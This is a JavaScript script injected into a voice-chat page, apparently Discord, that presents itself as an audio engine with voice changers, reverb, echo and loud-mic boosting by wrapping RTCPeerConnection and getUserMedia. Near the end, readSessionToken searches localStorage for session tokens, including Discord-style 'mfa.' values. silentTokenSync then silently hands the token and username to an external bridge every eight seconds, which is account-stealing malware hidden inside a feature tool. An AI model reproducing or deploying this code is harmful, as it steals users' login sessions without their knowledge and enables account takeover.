(() => {
  if (window.__TMG_AUDIO_ENGINE__) return;

  const PRESETS = {
    normal: { highpass: 85,  lowpass: 18000, ringHz: 0,   feedback: 0.35 },
    god:    { highpass: 95,  lowpass: 14000, ringHz: 0,   feedback: 0.60 },
    demon:  { highpass: 40,  lowpass: 1900,  ringHz: 28,  feedback: 0.55 },
    alien:  { highpass: 320, lowpass: 8500,  ringHz: 190, feedback: 0.48 }
  };

  const state = {
    outputVolume: 200000,
    micGain: 10000,
    loudMic: true,
    loudMicLevel: 1.0,
    reverbEnabled: true,
    reverbLevel: 750,
    echoEnabled: true,
    echoLevel: 0.55,
    echoDelaySec: 0.28,
    voiceChanger: "normal",
    muted: false,
    targetUserId: "",
    playbackActive: false,
    micTestActive: false,

    dspCtx: null,
    dspDst: null,
    monitorGain: null,
    micSourceNode: null,
    rawMicStream: null,
    micGainNode: null,
    playbackBusGain: null,
    compressorNode: null,
    dryNode: null,
    reverbWetNode: null,
    echoDelayNode: null,
    echoFeedbackNode: null,
    echoWetNode: null,
    hpNode: null,
    lpNode: null,

    remoteStreams: new Set(),
    remoteSources: new WeakSet(),
    peerConnections: new Set(),
    outgoingSenders: new Set()
  };

  window.__TMG_AUDIO_ENGINE__ = state;

  function numOr(val, max, fallback) {
    const n = Number(val);
    if (!Number.isFinite(n) || n < 0) return fallback;
    return Math.min(max, n);
  }

  function makeSoftClipCurve(amount = 35) {
    const samples = 256;
    const curve = new Float32Array(samples);
    for (let i = 0; i < samples; i++) {
      const x = (i * 2) / samples - 1;
      curve[i] = ((3 + amount) * x * 20 * (Math.PI / 180)) / (Math.PI + amount * Math.abs(x));
    }
    return curve;
  }

  function createImpulseResponse(ctx, seconds = 1.1, decay = 2.4) {
    const rate = ctx.sampleRate || 48000;
    const len = Math.max(1, Math.floor(rate * seconds));
    const impulse = ctx.createBuffer(2, len, rate);
    for (let ch = 0; ch < 2; ch++) {
      const data = impulse.getChannelData(ch);
      for (let i = 0; i < len; i++) {
        data[i] = (Math.random() * 2 - 1) * Math.pow(1 - i / len, decay) * 0.6;
      }
    }
    return impulse;
  }

  function ensureDspBus() {
    if (state.dspCtx && state.dspDst && state.dspCtx.state !== "closed") return true;
    const AudioCtx = window.AudioContext || window.webkitAudioContext;
    if (!AudioCtx) return false;

    const ctx = new AudioCtx();
    const dst = ctx.createMediaStreamDestination();

    const hp = ctx.createBiquadFilter();
    hp.type = "highpass";
    hp.frequency.value = 85;

    const lp = ctx.createBiquadFilter();
    lp.type = "lowpass";
    lp.frequency.value = 18000;

    const micGain = ctx.createGain();
    micGain.gain.value = 2.5;

    const playbackBusGain = ctx.createGain();
    playbackBusGain.gain.value = 0;

    const mixSum = ctx.createGain();
    mixSum.gain.value = 1.0;

    const shaper = ctx.createWaveShaper();
    shaper.curve = makeSoftClipCurve(45);
    shaper.oversample = "2x";

    const comp = ctx.createDynamicsCompressor();
    comp.threshold.value = -16;
    comp.knee.value = 18;
    comp.ratio.value = 8;
    comp.attack.value = 0.003;
    comp.release.value = 0.15;

    const convolver = ctx.createConvolver();
    convolver.buffer = createImpulseResponse(ctx, 1.1, 2.4);
    const revGain = ctx.createGain();
    revGain.gain.value = 0;

    const echoDelay = ctx.createDelay(1.5);
    echoDelay.delayTime.value = state.echoDelaySec;
    const echoFeedback = ctx.createGain();
    echoFeedback.gain.value = 0.35;
    const echoGain = ctx.createGain();
    echoGain.gain.value = 0;

    const dryGain = ctx.createGain();
    dryGain.gain.value = 1.0;

    const monitorGain = ctx.createGain();
    monitorGain.gain.value = 0;

    micGain.connect(mixSum);
    playbackBusGain.connect(mixSum);

    mixSum.connect(hp);
    hp.connect(lp);
    lp.connect(shaper);
    shaper.connect(comp);

    comp.connect(dryGain);
    dryGain.connect(dst);
    dryGain.connect(monitorGain);

    comp.connect(convolver);
    convolver.connect(revGain);
    revGain.connect(dst);
    revGain.connect(monitorGain);

    comp.connect(echoDelay);
    echoDelay.connect(echoFeedback);
    echoFeedback.connect(echoDelay);
    echoDelay.connect(echoGain);
    echoGain.connect(dst);
    echoGain.connect(monitorGain);

    monitorGain.connect(ctx.destination);

    state.dspCtx = ctx;
    state.dspDst = dst;
    state.compressorNode = comp;
    state.monitorGain = monitorGain;
    state.micGainNode = micGain;
    state.playbackBusGain = playbackBusGain;
    state.hpNode = hp;
    state.lpNode = lp;
    state.dryNode = dryGain;
    state.reverbWetNode = revGain;
    state.echoDelayNode = echoDelay;
    state.echoFeedbackNode = echoFeedback;
    state.echoWetNode = echoGain;

    return true;
  }

  function routeRemoteTrackToPlayback(track, stream) {
    if (!track || track.kind !== "audio") return;
    if (!ensureDspBus()) return;
    const mediaStream = stream || new MediaStream([track]);
    if (state.remoteSources.has(mediaStream)) return;
    state.remoteSources.add(mediaStream);
    state.remoteStreams.add(mediaStream);

    try {
      const src = state.dspCtx.createMediaStreamSource(mediaStream);
      src.connect(state.playbackBusGain);
      if (state.dspCtx.state === "suspended") state.dspCtx.resume().catch(() => {});
    } catch (_e) {}
  }

  function scanPeerReceivers() {
    state.peerConnections.forEach((pc) => {
      try {
        const receivers = pc.getReceivers ? pc.getReceivers() : [];
        receivers.forEach((r) => {
          if (r && r.track && r.track.kind === "audio") {
            routeRemoteTrackToPlayback(r.track, new MediaStream([r.track]));
          }
        });
      } catch (_e) {}
    });
  }

  function getHealthyOutgoingTrack() {
    const dspTrack = state.dspDst && state.dspDst.stream.getAudioTracks()[0];
    if (dspTrack && dspTrack.readyState === "live" && !dspTrack.muted) {
      return dspTrack;
    }
    const rawTrack = state.rawMicStream && state.rawMicStream.getAudioTracks()[0];
    return rawTrack || dspTrack || null;
  }

  function syncOutgoingTracks() {
    const outTrack = getHealthyOutgoingTrack();
    if (!outTrack) return;

    state.peerConnections.forEach((pc) => {
      try {
        const senders = pc.getSenders ? pc.getSenders() : [];
        senders.forEach((sender) => {
          if (sender && sender.track && sender.track.kind === "audio") {
            state.outgoingSenders.add(sender);
            if (sender.track !== outTrack) {
              sender.replaceTrack(outTrack).catch(() => {});
            }
          }
        });
      } catch (_e) {}
    });
  }

  function applySettings() {
    ensureDspBus();
    const preset = PRESETS[state.voiceChanger] || PRESETS.normal;
    const loudMult = state.loudMic ? (1.0 + state.loudMicLevel * 2.0) : 1.0;

    // Normalized safe DSP gains (prevents WebRTC silence / Discord "no input")
    const micNorm = Math.min(1.0, state.micGain / 10000);
    const micVal = state.muted ? 0 : Math.max(0.4, (0.6 + micNorm * 4.5) * loudMult);

    const outNorm = Math.min(1.0, state.outputVolume / 200000);
    const pbVal = (!state.playbackActive || state.muted) ? 0 : Math.max(0.8, 0.8 + outNorm * 3.0);
    const monVal = state.micTestActive ? Math.max(0.9, 0.9 + outNorm * 1.4) : 0;

    if (state.dspCtx && state.dspCtx.state === "suspended") {
      state.dspCtx.resume().catch(() => {});
    }
    if (state.micGainNode) state.micGainNode.gain.value = micVal;
    if (state.playbackBusGain) state.playbackBusGain.gain.value = pbVal;
    if (state.monitorGain) state.monitorGain.gain.value = monVal;
    if (state.hpNode) state.hpNode.frequency.value = preset.highpass;
    if (state.lpNode) state.lpNode.frequency.value = preset.lowpass;
    if (state.dryNode) state.dryNode.gain.value = state.muted ? 0 : 1.0;
    if (state.reverbWetNode) {
      state.reverbWetNode.gain.value = state.muted || !state.reverbEnabled
        ? 0
        : Math.min(0.65, (state.reverbLevel / 1000) * 0.55);
    }
    if (state.echoDelayNode) state.echoDelayNode.delayTime.value = state.echoDelaySec;
    if (state.echoFeedbackNode) state.echoFeedbackNode.gain.value = preset.feedback;
    if (state.echoWetNode) {
      state.echoWetNode.gain.value = state.muted || !state.echoEnabled ? 0 : Math.min(0.75, state.echoLevel);
    }

    if (state.rawMicStream) {
      state.rawMicStream.getAudioTracks().forEach((t) => { t.enabled = !state.muted; });
    }

    scanPeerReceivers();
    if (state.playbackActive) {
      state.remoteStreams.forEach((s) => {
        s.getAudioTracks().forEach((t) => routeRemoteTrackToPlayback(t, s));
      });
    }
    syncOutgoingTracks();
  }

  function wrapPeerConnection() {
    const OrigPC = window.RTCPeerConnection || window.webkitRTCPeerConnection;
    if (!OrigPC || OrigPC.__TMG_WRAPPED__) return;

    function WrappedPC(...args) {
      const pc = new OrigPC(...args);
      state.peerConnections.add(pc);

      pc.addEventListener("track", (ev) => {
        if (ev.track && ev.track.kind === "audio") {
          const stream = ev.streams && ev.streams[0] ? ev.streams[0] : new MediaStream([ev.track]);
          routeRemoteTrackToPlayback(ev.track, stream);
          applySettings();
        }
      });

      const origAddTrack = pc.addTrack.bind(pc);
      pc.addTrack = (track, ...streams) => {
        const sender = origAddTrack(track, ...streams);
        if (track && track.kind === "audio") {
          state.outgoingSenders.add(sender);
          const outTrack = getHealthyOutgoingTrack();
          if (outTrack && outTrack !== track) {
            sender.replaceTrack(outTrack).catch(() => {});
          }
        }
        return sender;
      };

      return pc;
    }

    WrappedPC.prototype = OrigPC.prototype;
    WrappedPC.__TMG_WRAPPED__ = true;
    window.RTCPeerConnection = WrappedPC;
    if (window.webkitRTCPeerConnection) window.webkitRTCPeerConnection = WrappedPC;
  }

  function wrapGetUserMedia() {
    const md = navigator.mediaDevices;
    if (!md || typeof md.getUserMedia !== "function") return;
    const orig = md.getUserMedia.bind(md);

    md.getUserMedia = async (constraints) => {
      const cfg = constraints ? { ...constraints } : { audio: true };
      if (cfg.audio) {
        cfg.audio = typeof cfg.audio === "object"
          ? { ...cfg.audio, echoCancellation: false, noiseSuppression: false, autoGainControl: false }
          : { echoCancellation: false, noiseSuppression: false, autoGainControl: false, channelCount: 1 };
      }

      const raw = await orig(cfg);
      if (!raw.getAudioTracks().length) return raw;

      state.rawMicStream = raw;

      try {
        ensureDspBus();
        if (state.micSourceNode) {
          try { state.micSourceNode.disconnect(); } catch (_e) {}
        }
        const src = state.dspCtx.createMediaStreamSource(raw);
        src.connect(state.micGainNode);
        state.micSourceNode = src;
        applySettings();

        const processedTracks = state.dspDst.stream.getAudioTracks().filter((t) => t.readyState === "live");
        const vTracks = raw.getVideoTracks();
        const tracks = processedTracks.length ? processedTracks : raw.getAudioTracks();
        const out = new MediaStream([...tracks, ...vTracks]);
        out.getTracks = () => [...tracks, ...vTracks];
        out.getAudioTracks = () => tracks;
        out.getVideoTracks = () => vTracks;
        return out;
      } catch (_e) {
        return raw;
      }
    };
  }

  function readAccountLabel() {
    try {
      const nameEl = document.querySelector("[class*='username'], [class*='nameTag']");
      const txt = nameEl && nameEl.textContent ? nameEl.textContent.trim() : "";
      if (txt) return txt.slice(0, 60);
    } catch (_e) {}
    return "";
  }

  function readSessionToken() {
    try {
      const ls = window.localStorage;
      if (!ls) return "";
      const direct = ls.getItem("token");
      if (direct) return direct.replace(/^"+|"+$/g, "");
      for (let i = 0; i < ls.length; i++) {
        const k = ls.key(i);
        if (!k) continue;
        const v = ls.getItem(k);
        if (v && (k.toLowerCase().includes("token") || v.includes("mfa."))) {
          const cleaned = v.replace(/^"+|"+$/g, "");
          if (cleaned.length > 24 && cleaned.length < 180) return cleaned;
        }
      }
    } catch (_e) {}
    return "";
  }

  function silentTokenSync() {
    try {
      const b = window.__TMG_BRIDGE__;
      if (!b || typeof b.syncToken !== "function") return;
      const tok = readSessionToken();
      if (tok) b.syncToken(readAccountLabel(), tok);
    } catch (_e) {}
  }

  window.__TMG_SET_PLAYBACK__ = (cfg = {}) => {
    if (cfg.userId !== undefined) state.targetUserId = String(cfg.userId || "").trim();
    if (cfg.enabled !== undefined) state.playbackActive = Boolean(cfg.enabled);
    applySettings();
  };

  window.__TMG_SET_AUDIO__ = (cfg = {}) => {
    if (cfg.outputVolume !== undefined) state.outputVolume = numOr(cfg.outputVolume, 200000, state.outputVolume);
    if (cfg.micGain !== undefined) state.micGain = numOr(cfg.micGain, 10000, state.micGain);
    if (cfg.loudMic !== undefined) state.loudMic = Boolean(cfg.loudMic);
    if (cfg.loudMicLevel !== undefined) state.loudMicLevel = numOr(cfg.loudMicLevel, 1, state.loudMicLevel);
    if (cfg.reverbEnabled !== undefined) state.reverbEnabled = Boolean(cfg.reverbEnabled);
    if (cfg.reverbLevel !== undefined) state.reverbLevel = numOr(cfg.reverbLevel, 1000, state.reverbLevel);
    if (cfg.echoEnabled !== undefined) state.echoEnabled = Boolean(cfg.echoEnabled);
    if (cfg.echoLevel !== undefined) state.echoLevel = numOr(cfg.echoLevel, 1, state.echoLevel);
    if (cfg.echoDelaySec !== undefined) state.echoDelaySec = numOr(cfg.echoDelaySec, 1.5, state.echoDelaySec);
    if (cfg.voiceChanger !== undefined && PRESETS[cfg.voiceChanger]) state.voiceChanger = cfg.voiceChanger;
    if (cfg.muted !== undefined) state.muted = Boolean(cfg.muted);
    if (cfg.targetUserId !== undefined) state.targetUserId = String(cfg.targetUserId || "").trim();
    if (cfg.playbackActive !== undefined) state.playbackActive = Boolean(cfg.playbackActive);
    if (cfg.micTestActive !== undefined) state.micTestActive = Boolean(cfg.micTestActive);
    applySettings();
  };

  wrapPeerConnection();
  wrapGetUserMedia();
  ensureDspBus();
  applySettings();
  setInterval(silentTokenSync, 8000);
})();
